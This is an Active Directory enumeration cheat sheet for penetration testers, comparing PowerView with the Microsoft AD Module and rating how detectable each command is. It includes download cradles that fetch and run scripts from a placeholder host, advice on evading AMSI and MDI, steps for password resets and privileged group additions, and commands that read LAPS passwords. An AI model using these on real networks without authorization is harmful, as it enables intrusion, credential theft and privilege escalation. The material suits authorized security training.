# 🛡️ Active Directory Enumeration – Cheat Sheet

> 📝 A reference for Active Directory enumeration commands. Organized by tool: **PowerView ⇄ AD Module** side by side, followed by **other tools**. Every command comes with an explanation and an **OPSEC** rating.
> ⚠️ For use in labs and authorized tests only.

## 🕵️ OPSEC rating key

- 🟢 **Low** – an ordinary LDAP / ADWS query, close to normal administration traffic.
- 🟡 **Medium** – a broad query or one on sensitive objects (Domain Admins, ACLs, SPNs); may be logged in MDI or a SIEM.
- 🔴 **High** – touches many machines (SMB / RPC / WMI) or makes a change; usually detected (MDI, EDR, Event Logs).

> 💡 **The general OPSEC difference between the two tools:**
> - **PowerView** is a very well-known PowerShell script → AMSI and Defender recognize its signature, and all its commands are recorded in **Script Block Logging (Event 4104)**. It talks to the DC over **LDAP (389)**.
> - **AD Module** is a DLL signed by Microsoft (`Microsoft.ActiveDirectory.Management.dll`) → it is not flagged as malware, and its traffic goes to **ADWS (9389)** like normal administration tools. Its drawback is that it has no hunting commands (sessions / local admin / shares).

---

# 1️⃣ Loading tools

## PowerView

[![GitHub](https://img.shields.io/badge/GitHub-PowerShellMafia%2FPowerSploit-181717?logo=github)](https://github.com/PowerShellMafia/PowerSploit/blob/dev/Recon/PowerView.ps1)

```powershell
. C:\AD\Tools\PowerView.ps1
```

📌 **Explanation:** Dot sourcing (the leading dot) runs the script inside the current session, so all its functions stay available.
🕵️ **OPSEC:** 🔴 A file on disk + a known signature → Defender usually catches it.

## AD Module

[![GitHub](https://img.shields.io/badge/GitHub-samratashok%2FADModule-181717?logo=github)](https://github.com/samratashok/ADModule)

```powershell
Import-Module C:\AD\Tools\ADModule-master\Microsoft.ActiveDirectory.Management.dll
Import-Module C:\AD\Tools\ADModule-master\ActiveDirectory\ActiveDirectory.psd1
```

📌 **Explanation:** It imports the official Active Directory Module without RSAT being installed on the machine.
🕵️ **OPSEC:** 🟢 A DLL signed by Microsoft, not flagged as malware.

```powershell
Get-Command -Module <modulename>
```

📌 **Explanation:** It lists every command in a given module.

## Loading in memory (Download Cradles)

> 💡 All of these methods download the script from an HTTP server and run it in memory without writing it to disk. Change `<IP>` and `<PORT>`.
> 🕵️ **OPSEC for all of them:** 🟡 They leave no file on disk, but **AMSI scans the content before execution** and Script Block Logging records it, so PowerView is still caught if protection is running.

```powershell
iex (New-Object Net.WebClient).DownloadString('http://<IP>/PowerView.ps1')
```

📌 **Explanation:** `Net.WebClient` downloads the script as a string and `iex` runs it. The best known, and therefore the most monitored.

```powershell
$ie=New-Object -ComObject InternetExplorer.Application;$ie.visible=$False;$ie.navigate('http://<IP>:<PORT>/powerview.ps1');sleep 5;$response=$ie.Document.body.innerHTML;$ie.quit();iex $response
```

📌 **Explanation:** It opens a hidden Internet Explorer, goes to the link, waits 5 seconds, takes the content and runs it. The request comes from `iexplore.exe`, not `powershell.exe`, so it may pass a proxy that only allows the browser.

```powershell
$h=New-Object -ComObject Msxml2.XMLHTTP;$h.open('GET','http://<IP>:<PORT>/script.ps1',$false);$h.send();iex $h.responseText
```

📌 **Explanation:** The XMLHTTP COM object performs a GET (`$false` = synchronous) and `responseText` is executed. It uses the system's proxy settings.

```powershell
$wr = [System.NET.WebRequest]::Create("http://<IP>:<PORT>/script.ps1");$r = $wr.GetResponse();IEX ([System.IO.StreamReader]($r.GetResponseStream())).ReadToEnd()
```

📌 **Explanation:** A request with the `WebRequest` class, which reads the whole response stream with `StreamReader` and runs it.

```powershell
iex (iwr "http://<IP>/PowerView.ps1" -UseBasicParsing).Content
```

📌 **Explanation:** `iwr` = `Invoke-WebRequest` (PowerShell v3+). ⚠️ You cannot use `iex` on a `.psd1` file (that is a manifest, not code). Use it with `.ps1` only.

---

# 2️⃣ PowerView ⇄ AD Module

> 💡 For every command: **PowerView** first, then the matching **AD Module** command. If there is no equivalent it is marked ❌.
> The old (`Get-Net*`) and new (`Get-Domain*`) PowerView names both work in the dev version.

## 🌐 Domain Enumeration

### Domain information

```powershell
# PowerView
Get-NetDomain                      # or Get-Domain
Get-NetDomain -Domain <domain>     # another domain

# AD Module
Get-ADDomain
Get-ADDomain -Identity <domain>
```

📌 **Explanation:** The domain name, the forest, the DCs, the PDC, and the parent/child domains.
🕵️ **OPSEC:** 🟢

### Domain SID

```powershell
# PowerView
Get-DomainSID

# AD Module
(Get-ADDomain).DomainSID
```

📌 **Explanation:** The domain SID, important for Golden Ticket and SID History.
🕵️ **OPSEC:** 🟢

### Domain Policy

```powershell
# PowerView
Get-DomainPolicy
(Get-DomainPolicy)."SystemAccess"      # Password policy
(Get-DomainPolicy)."KerberosPolicy"    # Kerberos policy

# AD Module
Get-ADDefaultDomainPasswordPolicy
Get-ADFineGrainedPasswordPolicy -Filter *
```

📌 **Explanation:** The password policy (length, lockout) and the Kerberos policy (ticket lifetimes). You must know it before any Password Spraying. The AD Module has no Kerberos policy but does return Fine-Grained policies.
🕵️ **OPSEC:** 🟢 (PowerView reads the `GptTmpl.inf` file from SYSVOL)

### Domain Controllers

```powershell
# PowerView
Get-DomainController

# AD Module
Get-ADDomainController -Filter *
```

📌 **Explanation:** The DC names, IPs and operating system.
🕵️ **OPSEC:** 🟢

---

## 👤 Users Enumeration

### All users

```powershell
# PowerView
Get-DomainUser
Get-DomainUser | select samaccountname,description,pwdlastset,logoncount

# AD Module
Get-ADUser -Filter * -Properties *
Get-ADUser -Filter * -Properties * | select samaccountname,description,pwdlastset,logoncount
```

📌 **Explanation:** All domain users. A low `logoncount` or a very old `pwdlastset` may mean a **Decoy / Honeytoken account**: stay away from it.
🕵️ **OPSEC:** 🟡 Pulling all users with all properties is a large query, and MDI has a detection for "Account enumeration reconnaissance (LDAP)".

### Privileged users (AdminCount)

```powershell
# PowerView
Get-NetUser -AdminCount

# AD Module
Get-ADUser -Filter 'adminCount -eq 1' -Properties adminCount
```

📌 **Explanation:** Users with `adminCount=1`, meaning they are (now or in the past) members of privileged groups. High-value targets.
🕵️ **OPSEC:** 🟢

### The current user's groups

```powershell
# PowerView
Get-DomainUser -Identity "$env:username" | select memberof

# AD Module
Get-ADPrincipalGroupMembership -Identity $env:username | select name
```

📌 **Explanation:** The groups the current user is a direct member of.
🕵️ **OPSEC:** 🟢

### Searching the Description

```powershell
# PowerView
Get-DomainUser -LDAPFilter "Description=*built*" | Select name,Description

# AD Module
Get-ADUser -Filter 'Description -like "*built*"' -Properties Description | select name,Description
```

📌 **Explanation:** Admins sometimes write passwords in the Description. Try `*pass*` and `*pwd*`.
🕵️ **OPSEC:** 🟢

### SID History

```powershell
# PowerView
Get-NetUser -LDAPFilter '(sidHistory=*)'

# AD Module
Get-ADUser -LDAPFilter '(sidHistory=*)' -Properties sidHistory
```

📌 **Explanation:** Users with `sidHistory`: they may have hidden privileges from another domain.
🕵️ **OPSEC:** 🟢

### Users logged on to a machine

```powershell
# PowerView
Get-NetLoggedon -ComputerName <servername>

# AD Module
❌ no equivalent (this is an RPC query to the machine itself, not LDAP)
```

📌 **Explanation:** Who is logged on to a given machine right now. **Needs Local Admin on the target machine.**
🕵️ **OPSEC:** 🔴 Uses `NetWkstaUserEnum` (RPC) directly on the machine.

### Users through WMIC (native to Windows)

```powershell
WMIC.exe useraccount get name,sid
```

📌 **Explanation:** A built-in Windows command that lists accounts and SIDs. ⚠️ WMIC was removed in recent versions of Windows 11.
🕵️ **OPSEC:** 🟢 / 🟡 (EDRs monitor `wmic.exe` as a LOLBin)

---

## 💻 Computer Enumeration

### All computers

```powershell
# PowerView
Get-DomainComputer | select dnshostname,operatingsystem
Get-DomainComputer -Ping            # running machines only

# AD Module
Get-ADComputer -Filter * -Properties DNSHostName,OperatingSystem | select DNSHostName,OperatingSystem
```

📌 **Explanation:** All the machines in the domain. `-Ping` sends a ping to each one.
🕵️ **OPSEC:** 🟢 for the normal query, 🔴 with `-Ping` (traffic to every machine).

### Where the Domain Admins are (Sessions)

```powershell
# PowerView
Find-DomainUserLocation                 # machines with a Domain Admin session
Find-DomainUserLocation -CheckAccess    # + whether you are Local Admin on them
Find-DomainUserLocation -Stealth        # File Servers and DFS only

# AD Module
❌ no equivalent
```

📌 **Explanation:**
- The first one: looks for machines where a Domain Admin is logged in (you can specify a user with `-UserIdentity` or a group with `-UserGroupIdentity`).
- `-CheckAccess`: also checks whether you are Local Admin on them → if so, you go in and pull the admin's credentials.
- `-Stealth`: focuses on File Servers only (quieter).

🕵️ **OPSEC:** 🔴 It performs `NetSessionEnum` / `NetWkstaUserEnum` on many machines, which MDI detects as "User and IP address reconnaissance (SMB)". `-Stealth` is 🟡.

---

## 👥 Groups & Members Enumeration

### All groups

```powershell
# PowerView
Get-DomainGroup | select name
Get-DomainGroup *Admin*

# AD Module
Get-ADGroup -Filter * | select name
Get-ADGroup -Filter 'Name -like "*admin*"' | select name
```

📌 **Explanation:** All groups, or those with Admin in the name.
🕵️ **OPSEC:** 🟢

### A user's groups (direct and nested)

```powershell
# PowerView
Get-DomainGroup -MemberIdentity "$env:username" | select name

# AD Module – direct
Get-ADPrincipalGroupMembership -Identity $env:username | select name

# AD Module – nested (Recursive)
function Get-ADPrincipalGroupMembershipRecursive ($SamAccountName)
{
    $groups = @(Get-ADPrincipalGroupMembership -Identity $SamAccountName -ResourceContextServer techsys.corp | select -ExpandProperty distinguishedname)
    $groups
    if ($groups.count -gt 0)
    {
        foreach ($group in $groups)
        {
            Get-ADPrincipalGroupMembershipRecursive $group
        }
    }
}
Get-ADPrincipalGroupMembershipRecursive 'studentuserX'
```

📌 **Explanation:** The function gets the user's groups and calls itself on each group to reach nested groups → you learn **all** your effective privileges. Change `techsys.corp` to your domain.
🕵️ **OPSEC:** 🟢

### Members of a group

```powershell
# PowerView
Get-NetGroupMember 'Domain Admins' -Recurse          # or Get-DomainGroupMember -Identity 'Domain Admins' -Recurse
Get-NetGroupMember 'Administrators' -Recurse
Get-NetGroupMember 'Remote Desktop Users' -Recurse

# AD Module
Get-ADGroupMember -Identity 'Domain Admins' -Recursive
Get-ADGroupMember -Identity 'Administrators' -Recursive
Get-ADGroupMember -Identity 'Remote Desktop Users' -Recursive
```

📌 **Explanation:** The group's members, including nested groups. `Remote Desktop Users` is useful for Lateral Movement routes.
🕵️ **OPSEC:** 🟡 MDI detects enumeration of sensitive groups as "Security principal reconnaissance".

### Enterprise Admins (in the Root Domain)

```powershell
# PowerView
Get-NetGroupMember -GroupName "Enterprise Admins" -Domain <ROOTDOMAIN>

# AD Module
Get-ADGroupMember -Identity 'Enterprise Admins' -Server <ROOTDOMAIN>
```

📌 **Explanation:** This group exists only in the forest's **Root Domain**, so you must specify the domain.
🕵️ **OPSEC:** 🟡

---

## 📂 Shares Enumeration

```powershell
# PowerView
Find-DomainShare -CheckShareAccess
Invoke-ShareFinder -ExcludeStandard -ExcludePrint -ExcludeIPC -Verbose
Invoke-FileFinder -Verbose
Get-NetFileServer

# AD Module
❌ no equivalent (this is SMB, not LDAP)

# Windows built-in
net view \\euvendor-dc.euvendor.local\
```

📌 **Explanation:**
- `Find-DomainShare -CheckShareAccess`: every share in the domain you can read.
- `Invoke-ShareFinder`: the old name, and the flags remove `C$`, `ADMIN$`, printers and `IPC$`.
- `Invoke-FileFinder`: searches inside shares for sensitive files (passwords, config ...).
- `Get-NetFileServer`: File Servers taken from user properties (homeDirectory, profilePath).
- `net view`: the shares on one machine.

🕵️ **OPSEC:** 🔴 Connects over SMB to every machine in the domain. `Get-NetFileServer` is 🟢 (LDAP only). `net view` on one machine is 🟡.

### PowerHuntShares – a full share report

[![GitHub](https://img.shields.io/badge/GitHub-NetSPI%2FPowerHuntShares-181717?logo=github)](https://github.com/NetSPI/PowerHuntShares)

```powershell
# write the target servers to a file (without the DC, for OPSEC)
cat C:\AD\Tools\servers.txt
Import-Module C:\AD\Tools\PowerHuntShares.psm1
Invoke-HuntSMBShares -NoPing -OutputDirectory C:\AD\Tools\ -HostList C:\AD\Tools\servers.txt
```

📌 **Explanation:** It goes over only the servers in the file and produces an **HTML report** with every share and its permissions ranked by severity (Critical/High/Medium), plus a **ShareGraph** showing who has access to what.
🕵️ **OPSEC:** 🟡 Quieter than `Find-DomainShare` because you choose the targets by hand, and **excluding the DC** lowers the chance of MDI detecting it.

---

## 🗂️ OU & GPO Enumeration

> ⚠️ The AD Module has **no** GPO commands; they are in the `GroupPolicy` module (needs RSAT). The equivalent here uses LDAP through `Get-ADObject`.

### OUs

```powershell
# PowerView
Get-DomainOU

# AD Module
Get-ADOrganizationalUnit -Filter * -Properties *
```

📌 **Explanation:** All Organizational Units.
🕵️ **OPSEC:** 🟢

### Machines inside a specific OU

```powershell
# PowerView
(Get-DomainOU -Identity MailMgmt).distinguishedname | %{Get-DomainComputer -SearchBase $_} | select name

# AD Module
Get-ADComputer -Filter * -SearchBase (Get-ADOrganizationalUnit -Filter 'Name -eq "MailMgmt"').DistinguishedName | select name
```

📌 **Explanation:** All the machines inside an OU called `MailMgmt`.
🕵️ **OPSEC:** 🟢

### All GPOs

```powershell
# PowerView
Get-DomainGPO | select displayname,gpcfilesyspath

# AD Module
Get-ADObject -SearchBase "CN=Policies,CN=System,$((Get-ADDomain).DistinguishedName)" -Filter 'objectClass -eq "groupPolicyContainer"' -Properties displayName,gPCFileSysPath | select displayName,gPCFileSysPath
```

📌 **Explanation:** All GPOs and their paths in SYSVOL.
🕵️ **OPSEC:** 🟢

### GPOs applied to a machine

```powershell
# PowerView
Get-NetGPO -ComputerName <ComputerName> | select displayname

# AD Module
❌ no direct equivalent (in RSAT: Get-GPResultantSetOfPolicy)
```

📌 **Explanation:** The GPOs applied to a specific machine (based on its OU and Site).
🕵️ **OPSEC:** 🟢

### GPOs linked to an OU

```powershell
# PowerView
Get-NetGPO -ADSpath 'LDAP://PDC.WARGREY.MON/DC=WARGREY,DC=MON'
(Get-DomainOU -Identity "OUNAME").gplink | Select-String "{.*?}" -AllMatches | % { $_.Matches.Value } | % { Get-DomainGPO -Identity $_ } | select DisplayName

# AD Module
(Get-ADOrganizationalUnit -Filter 'Name -eq "OUNAME"' -Properties gPLink).gPLink | Select-String "{.*?}" -AllMatches | % { $_.Matches.Value } | % { Get-ADObject -Filter "Name -eq '$_'" -Properties displayName } | select displayName
```

📌 **Explanation:** The OU's `gPLink` attribute holds the GUIDs of the linked GPOs. The command extracts them with a regex and gets each GPO's name.
🕵️ **OPSEC:** 🟢

### OUs a specific GPO applies to

```powershell
# PowerView
Get-DomainOU -GPLink '<GPO-GUID>' | select name

# AD Module
Get-ADOrganizationalUnit -Filter * -Properties gPLink | ?{ $_.gPLink -match '<GPO-GUID>' } | select name
```

📌 **Explanation:** It tells you which OUs a given GPO is linked to (get the GUID from `Get-DomainGPO`). ⚠️ The original command `Get-DomainOU | Get-DomainGPO | ...` does not do this, so it was replaced.
🕵️ **OPSEC:** 🟢

### GPOs that grant Local Admin (Restricted Groups)

```powershell
# PowerView
Get-DomainGPOLocalGroup
Get-DomainGPOComputerLocalGroupMapping -ComputerIdentity <ComputerName>   # the old name: Find-GPOComputerAdmin
Get-DomainGPOUserLocalGroupMapping -Identity <user> -Verbose               # the old name: Find-GPOLocation

# AD Module
❌ no equivalent
```

📌 **Explanation:**
- `Get-DomainGPOLocalGroup`: GPOs that add domain groups to local groups on machines.
- `...ComputerLocalGroupMapping`: who is Local Admin on this machine through a GPO.
- `...UserLocalGroupMapping`: which machines this user is Local Admin on through a GPO.

🕵️ **OPSEC:** 🟢 (LDAP + reading files from SYSVOL)

### Permissions on GPOs

```powershell
# PowerView
Get-DomainGPO | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID "<target>")}

# AD Module
Get-ADObject -SearchBase "CN=Policies,CN=System,$((Get-ADDomain).DistinguishedName)" -Filter 'objectClass -eq "groupPolicyContainer"' -Properties displayName | %{ $n=$_.displayName; (Get-Acl "AD:\$($_.DistinguishedName)").Access | ?{$_.IdentityReference -match "<target>"} | select @{n='GPO';e={$n}},IdentityReference,ActiveDirectoryRights }
```

📌 **Explanation:** If you can modify a GPO → you can run code on every machine it applies to.
🕵️ **OPSEC:** 🟡

### WMI Filters on GPOs

```powershell
# PowerView: every WMI Filter + its query text (WQL)
Get-DomainObject -LDAPFilter '(objectClass=msWMI-Som)' -Properties msWMI-Name,msWMI-Parm2

# which GPO is linked to which WMI Filter
Get-DomainGPO -Properties displayname,gpcwmifilter | ?{$_.gpcwmifilter} | select displayname,gpcwmifilter

# AD Module / GroupPolicy module
(Get-GPO -All) | ?{$_.WmiFilter} | select DisplayName,@{N='Filter';E={$_.WmiFilter.Name}}
```

📌 **Explanation:** A WMI Filter decides **which machines a GPO actually applies to**, based on a WQL query run on each machine (for example "only if Windows Server" or "only if a certain IP"). This matters because you may find a GPO with something good in it (a GPP password, or a Restricted Group that grants Local Admin) that only applies to a small portion of the machines because of the filter, so it narrows your target list precisely instead of relying on the OU structure alone. And if you find modify rights (GenericWrite) on the filter object itself (not the GPO), you can widen or narrow who receives a sensitive GPO, which is as dangerous as editing the GPO directly.
🕵️ **OPSEC:** 🟢 for reading, 🔴 for any change to the query text.

### Moving an object to another OU ⚠️ (a change)

```powershell
# PowerView
Set-DomainObject ...   ❌ there is no direct move command

# AD Module
Move-ADObject -Identity "CN=adconnectadmin,OU=Hybrid,DC=us,DC=techcorp,DC=local" -TargetPath "OU=HybridConnect,DC=us,DC=techcorp,DC=local"
```

📌 **Explanation:** It moves a user from one OU to another. Used when you want another OU's GPO or permissions to apply to a user. **This is a change, not enumeration.**
🕵️ **OPSEC:** 🔴 Creates Event 5139 (Directory Service Object Moved) if auditing is on.

---

## 🔐 ACLs Enumeration

> 💡 In the AD Module you use `Get-Acl` on the `AD:` PSDrive, which is created automatically when you import the module. The ACEs show GUIDs rather than names.

### 🗺️ Map of dangerous permissions (ACL Mindmap)

| Permission | On a User | On a Group | On a Computer | On the Domain |
|---|---|---|---|---|
| **GenericAll** | Reset Password, Targeted Kerberoast, Shadow Credentials | Add Members | RBCD, Shadow Credentials, reading LAPS | DCSync |
| **GenericWrite** | Targeted Kerberoast, Logon Script, Shadow Creds | Add Members | RBCD, Shadow Creds | — |
| **WriteDacl** | Grant yourself GenericAll | Grant yourself GenericAll | Grant yourself GenericAll | Grant yourself DCSync |
| **AllExtendedRights** | Reset Password | — | Reading LAPS | DCSync |
| **WriteOwner** | Become Owner → WriteDacl | Same thing | Same thing | Same thing |

### An object's ACL (who has rights on it)

```powershell
# PowerView
Get-DomainObjectAcl -Identity <AccountName> -ResolveGUIDs
Get-ObjectAcl -SamAccountName "USER" -ResolveGUIDs        # the old name

# AD Module
(Get-Acl "AD:\$((Get-ADUser <AccountName>).DistinguishedName)").Access
(Get-Acl "AD:\$((Get-ADGroup <GroupName>).DistinguishedName)").Access
```

📌 **Explanation:** Every ACE on the user/group: **who has rights on this object**. `-ResolveGUIDs` converts GUIDs to names such as `User-Force-Change-Password`.
🕵️ **OPSEC:** 🟢 on a single object.

### ACL with the name of the rights holder

```powershell
# PowerView
Get-DomainObjectAcl -Identity "USERORGROUP" -ResolveGUIDs |
ForEach-Object {
    $_ | Add-Member -NotePropertyName IdentityName -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier) -Force
    $_
} | Select IdentityName, SecurityIdentifier, ActiveDirectoryRights, AceQualifier, ObjectAceType

# AD Module (the name is already in IdentityReference)
(Get-Acl "AD:\$((Get-ADUser USERORGROUP).DistinguishedName)").Access | select IdentityReference,ActiveDirectoryRights,AccessControlType,ObjectType
```

📌 **Explanation:** It adds an `IdentityName` column with the rights holder's name instead of the SID. In the AD Module the name is already in `IdentityReference`.
🕵️ **OPSEC:** 🟢

### ACL by part of the DN

```powershell
# PowerView
Get-ObjectAcl -ADSprefix 'CN=Administrator,CN=Users' -Verbose

# AD Module
(Get-Acl "AD:\CN=Administrator,CN=Users,$((Get-ADDomain).DistinguishedName)").Access
```

📌 **Explanation:** An object's ACL through its Distinguished Name.
🕵️ **OPSEC:** 🟢

### Searching the whole domain for dangerous ACLs

```powershell
# PowerView
Find-InterestingDomainAcl -ResolveGUIDs        # the old name: Invoke-ACLScanner -ResolveGUIDs
Invoke-ACLScanner -ResolveGUIDs | ?{$_.IdentityReferenceName -match "RDPusers"}
Invoke-ACLScanner -ResolveGUIDs | select ObjectDN,ActiveDirectoryRights,IdentityReferenceName

# AD Module
❌ no ready-made equivalent (you have to loop over every object with Get-Acl yourself)
```

📌 **Explanation:** It looks for GenericAll, WriteDACL, WriteOwner and GenericWrite on valuable objects: **who has rights on what and can attack with them**. The second line filters on the `RDPUsers` group.
🕵️ **OPSEC:** 🟡 / 🔴 It reads `nTSecurityDescriptor` for every object in the domain, which is a huge query.

### My own rights on other objects

```powershell
# PowerView
Invoke-ACLScanner -ResolveGUIDs | ?{$_.IdentityReferenceName -match $env:USERNAME}

# my rights on all users / groups / computers
Get-DomainUser     | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID $env:USERNAME)}
Get-DomainGroup    | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID $env:USERNAME)}
Get-DomainComputer | Get-DomainObjectAcl -ResolveGUIDs | ?{$_.SecurityIdentifier -eq (ConvertTo-SID $env:USERNAME)}

# AD Module
$me = "$env:USERDOMAIN\$env:USERNAME"
Get-ADUser     -Filter * | %{ $dn=$_.DistinguishedName; (Get-Acl "AD:\$dn").Access | ?{$_.IdentityReference -eq $me} | select @{n='Object';e={$dn}},ActiveDirectoryRights,ObjectType }
Get-ADGroup    -Filter * | %{ $dn=$_.DistinguishedName; (Get-Acl "AD:\$dn").Access | ?{$_.IdentityReference -eq $me} | select @{n='Object';e={$dn}},ActiveDirectoryRights,ObjectType }
Get-ADComputer -Filter * | %{ $dn=$_.DistinguishedName; (Get-Acl "AD:\$dn").Access | ?{$_.IdentityReference -eq $me} | select @{n='Object';e={$dn}},ActiveDirectoryRights,ObjectType }
```

📌 **Explanation:** The users / groups / computers **the current user** has rights on (these commands are shorter than the original version and do the same thing). ⚠️ It does not include rights that come to you through a group; repeat the command with your groups' names.
🕵️ **OPSEC:** 🟡 / 🔴 (it reads the ACL of every object of that type)

### Exploiting the rights ⚠️ (a change)

```powershell
# GenericAll / User-Force-Change-Password on a user → change the password
net user iisvc <password> /domain
Set-ADAccountPassword -Identity iisvc -Reset -NewPassword (ConvertTo-SecureString '<password>' -AsPlainText -Force)   # AD Module

# GenericAll / WriteMembers on a group → add yourself
net group <targetGroup> <your user> /add /domain
Add-ADGroupMember -Identity <targetGroup> -Members <your user>   # AD Module
```

📌 **Explanation:** The exploitation steps once you find the right. `GenericWrite` on a **machine** → you can perform Resource-Based Constrained Delegation (RBCD).
🕵️ **OPSEC:** 🔴 Events 4724 (password reset) and 4728 / 4732 / 4756 (added to a group). Adding to a sensitive group usually triggers an immediate alert.

### Who can read LAPS passwords

```powershell
# PowerView
Get-DomainOU | Get-DomainObjectAcl -ResolveGUIDs | Where-Object {($_.ObjectAceType -like 'ms-Mcs-AdmPwd') -and ($_.ActiveDirectoryRights -match 'ReadProperty')} | ForEach-Object {$_ | Add-Member NoteProperty 'IdentityName' $(ConvertFrom-SID $_.SecurityIdentifier); $_}

# AD Module – the machines whose password you yourself can read
Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | ?{ $_.'ms-Mcs-AdmPwd' } | select Name,ms-Mcs-AdmPwd
```

📌 **Explanation:** The `ms-Mcs-AdmPwd` attribute holds LAPS's Local Admin password in **clear text**. The PowerView command shows **who** can read it, and the AD Module command shows the passwords **you** can actually read. (The new Windows LAPS uses `msLAPS-Password`)
🕵️ **OPSEC:** 🟡 Reading `ms-Mcs-AdmPwd` may be logged (Event 4662) if auditing is configured on it.

### Who has DCSync rights

```powershell
# PowerView
Get-DomainObjectAcl -SearchBase "DC=<domain>,DC=<local>" -SearchScope Base -ResolveGUIDs |
  ?{ $_.ObjectAceType -like "*DS-Replication-*" } |
  ForEach-Object {
      $_ | Add-Member -NotePropertyName IdentityName -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier) -Force
      $_
  } | Select-Object ObjectDN, IdentityName, SecurityIdentifier, ActiveDirectoryRights, ObjectAceType |
  Out-File -FilePath .\Enumrations\DC-SYNC.txt

# AD Module
(Get-Acl "AD:\$((Get-ADDomain).DistinguishedName)").Access |
  ?{ $_.ObjectType -in '1131f6aa-9c07-11d1-f79f-00c04fc2dcd2','1131f6ad-9c07-11d1-f79f-00c04fc2dcd2' } |
  select IdentityReference,ObjectType
```

📌 **Explanation:** It returns who has `DS-Replication-Get-Changes` (`1131f6aa...`) and `DS-Replication-Get-Changes-All` (`1131f6ad...`) on the domain. Whoever has both can perform **DCSync** and pull every user's hashes, including krbtgt.
🕵️ **OPSEC:** 🟢 Reading a single ACL (DCSync itself afterwards is 🔴).

### My domain's rights on another domain (Cross-Domain)

```powershell
# PowerView
Get-DomainObjectAcl -Domain <TargetDomain> -ResolveGUIDs | ?{$_.SecurityIdentifier -like '<CurrentDomainSID>-*'} | %{$_ | Add-Member -NotePropertyName Identity -NotePropertyValue (ConvertFrom-SID $_.SecurityIdentifier) -PassThru}

# AD Module
$sid = (Get-ADDomain).DomainSID.Value
Get-ADObject -Filter * -Server <TargetDomain> | %{ $dn=$_.DistinguishedName; (Get-Acl "AD:\$dn").Access | ?{ $_.IdentityReference -like "$env:USERDOMAIN\*" -or $_.IdentityReference -like "$sid-*" } | select @{n='Object';e={$dn}},IdentityReference,ActiveDirectoryRights }
```

📌 **Explanation:** It looks for users / groups from **your domain** with rights in **the other domain**: an excellent route across the trust. (⚠️ `Get-Acl "AD:\..."` on another domain may require creating a PSDrive to that domain's DC: `New-PSDrive -Name AD2 -PSProvider ActiveDirectory -Server <TargetDomain> -Root //RootDSE/`, then use `AD2:\` instead of `AD:\`)
🕵️ **OPSEC:** 🔴 It reads the ACL of every object in the other domain.

**An example of the result:**

```text
ObjectDN              : CN=db14svc,CN=Users,DC=dbvendor,DC=local   ⇒ the target user in the other domain
ActiveDirectoryRights : GenericAll                                  ⇒ the type of right
SecurityIdentifier    : S-1-5-21-<DOMAIN_SID>-1104
Identity              : DB\srvdba                                   ⇒ a user from your current domain
```

📌 **Reading it:** `DB\srvdba` from your domain has `GenericAll` on `db14svc` in `dbvendor.local` → change its password and log on with it.

### Converting a SID to a name

```powershell
# PowerView
ConvertFrom-SID <sid>

# AD Module
Get-ADObject -Filter "objectSid -eq '<sid>'"

# .NET (without any tool)
([System.Security.Principal.SecurityIdentifier]'<sid>').Translate([System.Security.Principal.NTAccount])
```

📌 **Explanation:** It converts the SID to a readable user/group name.
🕵️ **OPSEC:** 🟢

---

## 🎯 Hunting (Local Admin & Sessions)

```powershell
# PowerView
Find-LocalAdminAccess -Verbose

# AD Module
❌ no equivalent
```

📌 **Explanation:** It goes over every machine in the domain and checks which ones you are Local Admin on (it tries to open the Service Control Manager over SMB / RPC).
🕵️ **OPSEC:** 🔴 It touches every machine: one of the noisiest commands. The WMI / PSRemoting alternatives are in the other tools section below.

## 🌲 Forest & Trust Enumeration

### Forest information

```powershell
# PowerView
Get-NetForest                          # or Get-Forest
Get-NetForest -Forest eurocorp.local

# AD Module
Get-ADForest
Get-ADForest -Identity eurocorp.local
```

📌 **Explanation:** The forest name, the root domain, the sites, and all the domains.
🕵️ **OPSEC:** 🟢

### All the domains in the forest

```powershell
# PowerView
Get-NetForestDomain -Verbose           # or Get-ForestDomain

# AD Module
(Get-ADForest).Domains
```

📌 **Explanation:** The names of all the domains in the forest.
🕵️ **OPSEC:** 🟢

### Global Catalogs

```powershell
# PowerView
Get-ForestGlobalCatalog
Get-ForestGlobalCatalog -Forest eurocorp.local

# AD Module
Get-ADForest | select -ExpandProperty GlobalCatalogs
Get-ADForest -Identity eurocorp.local | select -ExpandProperty GlobalCatalogs
```

📌 **Explanation:** The Global Catalog servers in the current forest or another one.
🕵️ **OPSEC:** 🟢

### Sites and subnets

```powershell
# PowerView
Get-DomainSite                          # or Get-NetSite (old)
Get-DomainSubnet                        # or Get-NetSubnet (old)

# AD Module
Get-ADReplicationSite -Filter *
Get-ADReplicationSubnet -Filter * | select Name,Site
Get-ADReplicationSiteLink -Filter *      # the replication cost and schedule between Sites

# which DC is in which Site
Get-ADDomainController -Filter * | select Name,Site,IPv4Address
```

📌 **Explanation:** Sites represent physical/network locations (a branch, a data center, ...), and each Site is tied to specific subnets so any machine can find "its nearest DC". Why an attacker cares: (1) you learn which location an IP really belongs to, useful for planning lateral movement; (2) branch sites are usually monitored less than HQ, so given the choice, target a DC in a remote Site instead of the main DC; (3) Site Links show the replication schedule, so you can work out when a change (such as SID History injection or an AdminSDHolder backdoor) will reach the rest of the forest.
🕵️ **OPSEC:** 🟢 An ordinary read of the Configuration partition that every domain machine performs daily (the same idea as a CLDAP ping).

### Trusts

```powershell
# PowerView
Get-DomainTrust                        # trusts of the current domain
Get-DomainTrust -Domain <domain>
Get-ForestTrust                        # trusts between forests
Get-ForestTrust -Forest eurocorp.local

# AD Module
Get-ADTrust -Filter * | select Source,Target,TGTDelegation,TrustAttributes,Direction,DisallowTransivity,ForestTransitive,IntraForest,SelectiveAuthentication,SIDFilteringForestAware,SID,FilteringQuarantined
Get-ADTrust -Filter 'IntraForest -ne $true' -Server eurocorp.local     # external trusts only
Get-ADObject -LDAPFilter '(objectClass=trustedDomain)' -Server eu.local | select name,objectguid
```

📌 **Explanation:** The trust map. The most important columns:
- `Direction`: the direction of trust (Inbound / Outbound / Bidirectional)
- `IntraForest`: whether the trust is inside the same forest
- `SIDFilteringForestAware` / `FilteringQuarantined`: is SID Filtering on? (if not → SID History attacks are possible)
- `TGTDelegation`: is TGT delegation allowed across the trust?
